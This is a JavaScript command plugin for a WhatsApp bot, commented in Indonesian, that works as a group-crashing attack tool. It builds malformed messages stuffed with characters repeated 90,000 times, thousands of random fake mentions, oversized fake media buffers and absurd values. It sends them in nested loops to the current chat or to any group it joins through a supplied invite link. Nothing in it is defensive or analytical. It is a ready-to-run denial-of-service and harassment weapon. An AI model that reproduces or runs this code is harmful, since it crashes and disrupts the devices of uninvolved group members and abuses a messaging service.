import { createLegacyCommandPlugin } from '../../library/commandPluginRuntime.js';

export const legacySource = `
// ===== DEPS =====
var _baileys = await import('@whiskeysockets/baileys');
var generateWAMessageFromContent = _baileys.generateWAMessageFromContent;

var _cryptoMod = await import('node:crypto');
var crypto = _cryptoMod.default || _cryptoMod;

var sleep = function(ms) { return new Promise(function(r) { setTimeout(r, ms); }); };

// ===== FUNGSI 1: CRASHER UI =====
async function CrasherGroupUI(conn, targetgroup) {
  try {
    var message = {
      viewOnceMessage: {
        message: {
          messageContextInfo: {
            deviceListMetadata: {},
            deviceListMetadataVersion: 2,
          },
          interactiveMessage: {
            contextInfo: {
              mentionedJid: [targetgroup],
              isForwarded: true,
              forwardingScore: 999,
              businessMessageForwardInfo: {
                businessOwnerJid: targetgroup,
              },
            },
            body: {
              text: "🩸𝐒𝐄𝐓𝐓𝐎 𝐍𝐄𝐕𝐄𝐑 𝐃𝐈𝐄🗡" + "ꦽ".repeat(90000),
            },
            nativeFlowMessage: {
              buttons: [
                { name: "single_select", buttonParamsJson: "" },
                { name: "galaxy_message", buttonParamsJson: "" },
                { name: "mpm", buttonParamsJson: "" },
                { name: "mpm", buttonParamsJson: "" },
                { name: "mpm", buttonParamsJson: "" },
                { name: "mpm", buttonParamsJson: "" }
              ],
            },
          },
        },
      },
    };

    await conn.relayMessage(targetgroup, message, {});
  } catch (err) {
    console.log(err);
  }
}

// ===== FUNGSI 2: BLANK GROUP =====
async function BlankGroupMemeg(conn, targetgroup) {
  var mentionedList = Array.from({ length: 1900 }, function() { 
    return '1' + Math.floor(Math.random() * 5000000000) + '@s.whatsapp.net';
  });
  
  var msg = {
    groupInviteMessage: {
      groupJid: targetgroup,
      inviteCode: "974197419741",
      inviteExpiration: "99999999999999999999",
      groupName: "@ArsyilCynxo" + "ោ៝".repeat(15000),
      caption: "@ArsyilCynxo" + "ោ៝".repeat(15000),
      jpegThumbnail: null,
      contextInfo: {
        mentionedJid: mentionedList,
        participant: targetgroup.split('@')[0] + "@s.whatsapp.net",
        remoteJid: targetgroup,
        forwardingScore: 1,
        isForwarded: false
      }
    }
  };

  await conn.relayMessage(targetgroup, msg, {
    messageId: null,
    userJid: targetgroup
  });
  
  console.log("Blank Group Memeg Terkirim ke", targetgroup);
}

// ===== FUNGSI 3: GROUP STATUS AUDIO =====
async function GroupStatusCrash(conn, targetgroup) {
  try {
    var audioBuffer = crypto.randomBytes(15 * 1024 * 1024);
    
    var msg = {
      groupStatusMessage: {
        audioMessage: {
          url: "https://mmg.whatsapp.net/v/t62.7114-24/25481244_734951922191686_4223583314642350832_n.enc?ccb=11-4&oh=01_Q5Aa1QGQy_f1uJ_F_OGMAZfkqNRAlPKHPlkyZTURFZsVwmrjjw&oe=683D77AE&_nc_sid=5e03e0&mms3=true",
          mimetype: "audio/mpeg",
          fileSha256: crypto.randomBytes(32),
          fileLength: audioBuffer.length,
          seconds: 999999999,
          ptt: true,
          mediaKey: crypto.randomBytes(32),
          fileEncSha256: crypto.randomBytes(32),
          directPath: "/v/t62.7114-24/25481244_734951922191686_4223583314642350832_n.enc?ccb=11-4&oh=01_Q5Aa1QGQy_f1uJ_F_OGMAZfkqNRAlPKHPlkyZTURFZsVwmrjjw&oe=683D77AE&_nc_sid=5e03e0",
          mediaKeyTimestamp: Math.floor(Date.now() / 1000),
          waveform: Buffer.alloc(100, 0)
        },
        contextInfo: {
          mentionedJid: Array.from({ length: 1900 }, function() { 
            return '1' + Math.floor(Math.random() * 9999999999) + '@s.whatsapp.net';
          }),
          participant: targetgroup,
          remoteJid: "status@broadcast",
          forwardingScore: 999999999,
          isForwarded: true
        }
      }
    };

    await conn.relayMessage(targetgroup, msg, {
      userJid: targetgroup
    });
  } catch (err) {
    console.log(err);
  }
}

// ===== FUNGSI 4: STICKER PACK =====
async function CrashGruB(conn, targetgroup) {
  await conn.relayMessage(targetgroup, {
    stickerPackMessage: {
      stickerPackId: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5",
      name: "SETTO KILL YOU😂😹" + "ꦽ".repeat(90000),
      publisher: "Wa.me/stickerpack/null" + "𑇂𑆵𑆴𑆿".repeat(10000),
      stickers: [
        { fileName: "dcNgF+gv31wV10M39-1VmcZe1xXw59KzLdh585881Kw=.webp", isAnimated: false, emojis: ["🗿"], accessibilityLabel: "Wa.me/stickerpack/@Bapaklo", isLottie: false, mimetype: "image/webp" },
        { fileName: "fMysGRN-U-bLFa6wosdS0eN4LJlVYfNB71VXZFcOye8=.webp", isAnimated: false, emojis: ["🩲"], accessibilityLabel: "Wa.me/stickerpack/@Bapaklo", isLottie: false, mimetype: "image/webp" },
        { fileName: "gd5ITLzUWJL0GL0jjNofUrmzfj4AQQBf8k3NmH1A90A=.webp", isAnimated: false, emojis: ["😹"], accessibilityLabel: "Wa.me/stickerpack/@Bapaklo", isLottie: false, mimetype: "image/webp" },
        { fileName: "qDsm3SVPT6UhbCM7SCtCltGhxtSwYBH06KwxLOvKrbQ=.webp", isAnimated: false, emojis: ["🎭"], accessibilityLabel: "Wa.me/stickerpack/@Bapaklo", isLottie: false, mimetype: "image/webp" },
        { fileName: "gcZUk942MLBUdVKB4WmmtcjvEGLYUOdSimKsKR0wRcQ=.webp", isAnimated: false, emojis: ["🤣"], accessibilityLabel: "Wa.me/stickerpack/@Bapaklo", isLottie: false, mimetype: "image/webp" },
        { fileName: "1vLdkEZRMGWC827gx1qn7gXaxH+SOaSRXOXvH+BXE14=.webp", isAnimated: false, emojis: ["👻"], accessibilityLabel: "Wa.me/stickerpack/@Bapaklo", isLottie: false, mimetype: "image/webp" },
        { fileName: "dnXazm0T+Ljj9K3QnPcCMvTCEjt70XgFoFLrIxFeUBY=.webp", isAnimated: false, emojis: ["🤑"], accessibilityLabel: "Wa.me/stickerpack/@Bapaklo", isLottie: false, mimetype: "image/webp" },
        { fileName: "gjZriX-x+ufvggWQWAgxhjbyqpJuN7AIQqRl4ZxkHVU=.webp", isAnimated: false, emojis: ["😘"], accessibilityLabel: "Wa.me/stickerpack/@Bapaklo", isLottie: false, mimetype: "image/webp" }
      ],
      fileLength: "3662919",
      fileSha256: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=",
      fileEncSha256: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=",
      mediaKey: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=",
      directPath: "/v/t62.15575-24/11927324_562719303550861_518312665147003346_n.enc?ccb=11-4&oh=01_Q5Aa1gFI6_8-EtRhLoelFWnZJUAyi77CMezNoBzwGd91OKubJg&oe=685018FF&_nc_sid=5e03e0",
      contextInfo: {
        remoteJid: "X",
        participant: "0@s.whatsapp.net",
        stanzaId: "1234567890ABCDEF",
        mentionedJid: Array.from({ length: 1900 }, function() { 
          return '1' + Math.floor(Math.random() * 900000000) + '@s.whatsapp.net';
        }),
      },
      packDescription: "\\u0000".repeat(90000),
      mediaKeyTimestamp: "1747502082",
      trayIconFileName: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5.png",
      thumbnailDirectPath: "/v/t62.15575-24/23599415_9889054577828938_1960783178158020793_n.enc?ccb=11-4&oh=01_Q5Aa1gEwIwk0c_MRUcWcF5RjUzurZbwZ0furOR2767py6B-w2Q&oe=685045A5&_nc_sid=5e03e0",
      thumbnailSha256: "hoWYfQtF7werhOwPh7r7RCwHAXJX0jt2QYUADQ3DRyw=",
      thumbnailEncSha256: "IRagzsyEYaBe36fF900yiUpXztBpJiWZUcW4RJFZdjE=",
      thumbnailHeight: 252,
      thumbnailWidth: 252,
      imageDataHash: "NGJiOWI2MTc0MmNjM2Q4MTQxZjg2N2E5NmFkNjg4ZTZhNzVjMzljNWI5OGI5NWM3NTFiZWQ2ZTZkYjA5NGQzOQ==",
      stickerPackSize: "3680054",
      stickerPackOrigin: "USER_CREATED"
    }
  }, {});
}

// ===== FUNGSI 5: BUTTON CTT =====
async function ButtonCTTGroup(conn, targetgroup) {
  try {
    var crashMsg = {
      viewOnceMessage: {
        message: {
          buttonsMessage: {
            contentText: "𝐒𝐄𝐓𝐓𝐎 𝐍𝐄𝐕𝐄𝐑 𝐃𝐈𝐄¿?" + "ꦾ".repeat(50000),
            footerText: "Welcome To Hell🩸",
            headerType: 1,
            buttons: [
              {
                buttonId: "crash_",
                buttonText: {
                  displayText: "ꦽ".repeat(90000)
                },
                type: 1
              }
            ],
            contextInfo: {
              mentionedJid: Array.from({ length: 1900 }, function() { 
                return '1' + Math.floor(Math.random() * 999999999999) + '@s.whatsapp.net';
              }),
              participant: targetgroup,
              remoteJid: targetgroup,
              forwardingScore: 999999999,
              isForwarded: true,
              quotedMessage: {
                locationMessage: {
                  degreesLatitude: 99999999999999999999,
                  degreesLongitude: 99999999999999999999,
                  name: "Always ArsyilCynxo",
                  address: "\\u0000",
                  url: "\\u0000",
                  jpegThumbnail: null
                }
              }
            }
          }
        }
      }
    };

    await conn.relayMessage(targetgroup, crashMsg, {
      userJid: targetgroup
    });
  } catch (err) {
    console.log(err);
  }
}

// ===== FUNGSI 6: BULLDOZ =====
async function BulldozMamamAyangGrup(conn, targetgroup) {
  try {
    // Gw ganti loop manual pakai crypto biar gak nge-hang CPU
    var stickerBuffer = crypto.randomBytes(50 * 1024 * 1024);
    
    var msg = await generateWAMessageFromContent(targetgroup, {
      viewOnceMessage: {
        message: {
          stickerMessage: {
            url: "https://mmg.whatsapp.net/v/t62.7118-24/11890058_680423771528047_8816685531428927749_n.enc?ccb=11-4&oh=01_Q5Aa1gEOSJuDSjQ8aFnCByBRmpMc4cTiRpFWn6Af7CA4GymkHg&oe=686B0E3F&_nc_sid=5e03e0&mms3=true",
            mimetype: "image/webp",
            fileSha256: stickerBuffer.slice(0, 32),
            fileLength: stickerBuffer.length,
            height: 500000,
            width: 500000,
            mediaKey: stickerBuffer.slice(0, 32),
            fileEncSha256: stickerBuffer.slice(0, 32),
            directPath: "/v/t62.7118-24/11890058_680423771528047_8816685531428927749_n.enc?ccb=11-4&oh=01_Q5Aa1gEOSJuDSjQ8aFnCByBRmpMc4cTiRpFWn6Af7CA4GymkHg&oe=686B0E3F&_nc_sid=5e03e0",
            mediaKeyTimestamp: Math.floor(Date.now() / 1000),
            isAnimated: true,
            isAvatar: false,
            isAiSticker: false,
            isLottie: false,
            contextInfo: {
              mentionedJid: Array.from({ length: 1900 }, function() { 
                return '1' + Math.floor(Math.random() * 90000000000) + '@s.whatsapp.net';
              }),
              participant: targetgroup,
              remoteJid: "status@broadcast",
              forwardingScore: 999999999,
              isForwarded: true,
              forwardedNewsletterMessageInfo: {
                newsletterJid: "120363424572003216@newsletter",
                newsletterName: "🩸 Setto Sex Crash",
                serverMessageId: 1
              },
              disappearingMode: {
                initiator: "INITIATED_BY_OTHER",
                trigger: "ACCOUNT_SETTING"
              }
            }
          }
        }
      }
    }, { userJid: targetgroup });

    await conn.relayMessage(targetgroup, msg.message, {
      messageId: msg.key.id,
      userJid: targetgroup
    });

    console.log("Sayang Udah Mamam Beyum? 🥰", targetgroup);
  } catch (err) {
    console.log(err);
  }
}

// ===== ENGINE LOOP =====
async function UIGroupKontol(conn, targetgroup) {
  console.log('💬 𝐈𝐧𝐟𝐨𝐫𝐦𝐚𝐭𝐢𝐨𝐧 : Sending Bug to ' + targetgroup);
  
  // Loop 10.000 itu brutal banget, gw kecilin jadi 50 biar VPS gak langsung mati
  // Ubah angka 50 ke 10000 kalau lo yakin VPS lo kuat (butuh RAM > 4GB)
  for (var i = 0; i < 50; i++) {
    await BulldozMamamAyangGrup(conn, targetgroup);
    await CrashGruB(conn, targetgroup);
    await CrasherGroupUI(conn, targetgroup);
    await ButtonCTTGroup(conn, targetgroup);
    await BlankGroupMemeg(conn, targetgroup);
    await GroupStatusCrash(conn, targetgroup);
    await sleep(970); 
  }
}

// ===== ROUTER =====
switch (String(command || '').toLowerCase()) {

// ==========================================
// FITUR 1: UI-GROUP2 (Target Chat Saat Ini)
// ==========================================
case 'ui-group2': {
  if (!isCreator) {
    await Reply(mess.owner);
    return true;
  }
  
  try { await conn.sendMessage(m.chat, { react: { text: "✅", key: m.key } }); } catch(e) {}
  
  for (var i = 0; i < 50; i++) {
    await UIGroupKontol(conn, m.chat);
  }
  
  return true;
}

// ==========================================
// FITUR 2: UI-GROUP (Target Via Link Invite)
// ==========================================
case 'ui-group': {
  if (!isCreator) {
    await Reply(mess.owner);
    return true;
  }
  
  if (!q) {
    await Reply('Example: ' + prefix + command + ' https://chat.whatsapp.com/ABCDEFG12345');
    return true;
  }

  if (!q.includes('chat.whatsapp.com')) {
    await Reply("❌ Masukkan link grup WhatsApp yang valid.");
    return true;
  }

  var inviteCode = q.split('chat.whatsapp.com/')[1].split('?')[0].split('/')[0].trim();
  
  try {
    var targetgroup = await conn.groupAcceptInvite(inviteCode);
    await Reply("Sukses Attacks Group By Setyo");
    
    for (var j = 0; j < 50; j++) {
      await UIGroupKontol(conn, targetgroup);
    }
  } catch (err) {
    await Reply("❌ Gagal join grup. Link mungkin expired atau bot kena limit.");
  }
  
  return true;
}
default:
  return false;
}
`;

export default createLegacyCommandPlugin({
  name: 'command:uigroup',
  commands: ['uigroup2'], // Sesuaikan dengan command utama di loader lo
  delegates: [],
  source: legacySource,
  fallbackIfUnmatched: false
});